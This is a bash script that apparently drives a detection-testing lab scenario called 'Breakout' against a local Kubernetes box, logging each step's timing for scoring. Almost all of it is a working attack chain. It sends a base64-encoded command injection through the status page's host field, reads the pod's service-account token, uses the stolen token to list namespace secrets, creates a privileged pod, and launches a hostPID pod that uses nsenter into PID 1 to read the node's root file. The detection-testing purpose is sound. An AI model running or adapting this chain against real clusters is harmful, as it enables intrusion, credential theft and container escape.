#!/usr/bin/env bash
# S5 "Breakout": from gd-kali, exploit the Acme status page (command injection) in a pod, steal its
# service-account token, read cluster secrets, then create privileged pods that escape to the node.
# Writes runs/S5/<UTC ts>/steps.jsonl (one line per step {name,start,end,marker}) for scoring.
#
# Only the app SA's real verbs are used (secrets get/list, pods create/delete, pods/log get). The SA has
# no pods/exec, so the escape runs as a privileged pod's own entrypoint and the flag comes back via pod log.
set -euo pipefail

VM=gd-lab
NODE=172.19.250.50          # the box's attacker-side IP (NodePort 30080, apiserver not exposed here)
API=https://10.43.0.1       # in-cluster apiserver (reached with the stolen token, from inside a pod)
NS=acme-web
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
OUT_DIR="${GD_RUN_DIR:-$ROOT/runs/S5/$(date -u +%Y%m%dT%H%M%SZ)}"
mkdir -p "$OUT_DIR"
STEPS="$OUT_DIR/steps.jsonl"; : > "$STEPS"
COMMANDS="$OUT_DIR/commands.jsonl"; : > "$COMMANDS"
echo "$NODE" > "$OUT_DIR/node_ip"

vm() { limactl shell "$VM" -- "$@"; }
vm_now() { vm date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }
marker() { vm openssl rand -hex 6; }

# Run a shell command on the box through the status page's command injection, from gd-kali. The payload is
# base64'd so no quoting survives the HTTP + shell + shell path; prints the command's stdout.
inj() {
  local b64; b64=$(printf '%s' "$1" | base64 | tr -d '\n')
  vm sudo docker exec gd-kali curl -s -m 60 \
    --data-urlencode "host=127.0.0.1 -c 1 -W 1 >/dev/null; echo $b64 | base64 -d | sh" \
    "http://$NODE:30080/check" \
  | vm python3 -c 'import sys,html,re; t=sys.stdin.read(); m=re.search(r"<pre>(.*)</pre>", t, re.S); sys.stdout.write(html.unescape(m.group(1)) if m else "")'
}

# Record a step: name, the payload (for the console), run it, bracket it with start/end + a marker.
step() {
  local name=$1 payload=$2 start end mk; mk=$(marker); start=$(vm_now)
  printf '{"name":%s,"start":%s,"cmd":%s}\n' "\"$name\"" "\"$start\"" "$(printf '%s' "$payload" | python3 -c 'import json,sys; print(json.dumps(sys.stdin.read()))')" >> "$COMMANDS"
  OUT=$(inj "$payload" || true)
  end=$(vm_now)
  printf '{"name":"%s","start":"%s","end":"%s","marker":"%s"}\n' "$name" "$start" "$end" "$mk" >> "$STEPS"
  printf '%s' "$OUT"
}

echo "[s5] target http://$NODE:30080/ (box up? run make box-up)"

# 1. Initial access: prove code execution in the pod.
step initial_access 'id; hostname' >/dev/null
sleep 15  # settle: let a late-indexed alert land before the next step caps the window

# 2. Credential access: read the pod's service-account token (the tool read trips Falco).
step credential_access 'cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null; echo read' >/dev/null
sleep 15

# 3. Discovery: list the namespace's secrets with the stolen token.
step discovery 'T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); curl -sk -H "Authorization: Bearer $T" '"$API"'/api/v1/namespaces/'"$NS"'/secrets >/dev/null; echo listed' >/dev/null
sleep 15

# 4. Privilege escalation: create a privileged pod (Kyverno flags it; in enforce mode this is blocked).
POD4='{"apiVersion":"v1","kind":"Pod","metadata":{"name":"escalate","namespace":"'"$NS"'"},"spec":{"containers":[{"name":"c","image":"docker.io/library/acme-status:local","imagePullPolicy":"Never","command":["sleep","120"],"securityContext":{"privileged":true,"runAsUser":0}}]}}'
B4=$(printf '%s' "$POD4" | base64 | tr -d '\n')
step privilege_escalation 'T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); echo '"$B4"' | base64 -d > /tmp/e.json; curl -sk -o /dev/null -X POST -H "Authorization: Bearer $T" -H "Content-Type: application/json" --data-binary @/tmp/e.json '"$API"'/api/v1/namespaces/'"$NS"'/pods; echo created' >/dev/null
sleep 15

# 5. Escape to the node: a privileged pod whose entrypoint nsenters PID 1 and reads the node's root flag,
#    returned through the pod log (the SA has no pods/exec, but it can read logs).
POD5='{"apiVersion":"v1","kind":"Pod","metadata":{"name":"escape","namespace":"'"$NS"'"},"spec":{"hostPID":true,"containers":[{"name":"c","image":"docker.io/library/acme-status:local","imagePullPolicy":"Never","command":["sh","-c","nsenter -t 1 -m -- cat /root/root.txt; sleep 300"],"securityContext":{"privileged":true,"runAsUser":0}}]}}'
B5=$(printf '%s' "$POD5" | base64 | tr -d '\n')
LOOT=$(step escape_to_node 'T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); echo '"$B5"' | base64 -d > /tmp/x.json; curl -sk -o /dev/null -X POST -H "Authorization: Bearer $T" -H "Content-Type: application/json" --data-binary @/tmp/x.json '"$API"'/api/v1/namespaces/'"$NS"'/pods; sleep 10; curl -sk -H "Authorization: Bearer $T" '"$API"'/api/v1/namespaces/'"$NS"'/pods/escape/log')
echo "[s5] node root flag via pod log: ${LOOT:-<none; kyverno enforce mode blocks this>}"

# Clean the attacker's pods so a re-run starts fresh (best effort).
vm sudo docker exec gd-k8s kubectl -n "$NS" delete pod escalate escape --ignore-not-found --force --grace-period=0 >/dev/null 2>&1 || true
echo "[s5] done; steps -> $STEPS"
